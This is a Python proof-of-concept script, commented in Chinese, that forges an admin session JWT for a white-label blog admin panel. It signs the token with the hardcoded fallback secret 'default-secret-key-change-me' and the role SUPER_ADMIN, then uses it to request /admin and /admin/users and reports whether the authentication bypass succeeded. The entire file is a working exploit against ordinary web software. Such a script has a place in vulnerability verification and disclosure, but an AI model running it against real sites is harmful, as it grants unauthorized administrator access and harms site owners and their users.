#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""白标前端管理后台 blog_session 默认密钥伪造器
用法: python3 blog_session_jwt_default_secret_forge.py https://<HOST> [secret]
原理: 源码 modules/auth/lib/auth.ts 中
      process.env.BLOG_SECRET_KEY || "default-secret-key-change-me"
      线上未设置环境变量时，任何持有该字符串的人都能签发管理员会话。
"""
import base64
import hashlib
import hmac
import json
import sys
import time
import urllib.request

DEFAULT_SECRET = "default-secret-key-change-me"
ROLE = "SUPER_ADMIN"


def b64(raw: bytes) -> bytes:
    return base64.urlsafe_b64encode(raw).rstrip(b"=")


def forge(payload: dict, secret: str) -> str:
    header = b64(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    body = b64(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = header + b"." + body
    sig = b64(hmac.new(secret.encode(), signing_input, hashlib.sha256).digest())
    return (signing_input + b"." + sig).decode()


def get(url: str, token: str = "") -> tuple:
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    if token:
        req.add_header("Cookie", "blog_session=" + token)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def main() -> None:
    base = sys.argv[1].rstrip("/")
    secret = sys.argv[2] if len(sys.argv) > 2 else DEFAULT_SECRET

    # 0) 基线：未认证必须是重定向
    code, body = get(base + "/admin")
    print("[baseline] GET /admin  ->", code, len(body), "bytes")
    if code in (200, 201):
        print("[!] 基线即为 200：后台可能本来就开放，本次伪造结论不成立，先排查")

    now = int(time.time())
    token = forge(
        {
            "id": "clxforged0001",
            "username": "admin",
            "role": ROLE,
            "iat": now,
            "exp": now + 86400,
        },
        secret,
    )
    print("[token] " + token)

    # 1) 主判据
    code, body = get(base + "/admin", token)
    text = body.decode("utf-8", "replace")
    markers = [m for m in ("Overview", "Settings", "Users", "Posts", "Logout") if m in text]
    print("[forged ] GET /admin  ->", code, len(body), "bytes; markers:", markers)
    ok = code == 200 and len(markers) >= 2

    # 2) 权限贯通
    code2, body2 = get(base + "/admin/users", token)
    print("[forged ] GET /admin/users ->", code2, len(body2), "bytes")
    ok = ok and code2 == 200

    print("[result ] " + ("AUTH BYPASS CONFIRMED" if ok else "not confirmed"))
    sys.exit(0 if ok else 1)


if __name__ == "__main__":
    main()
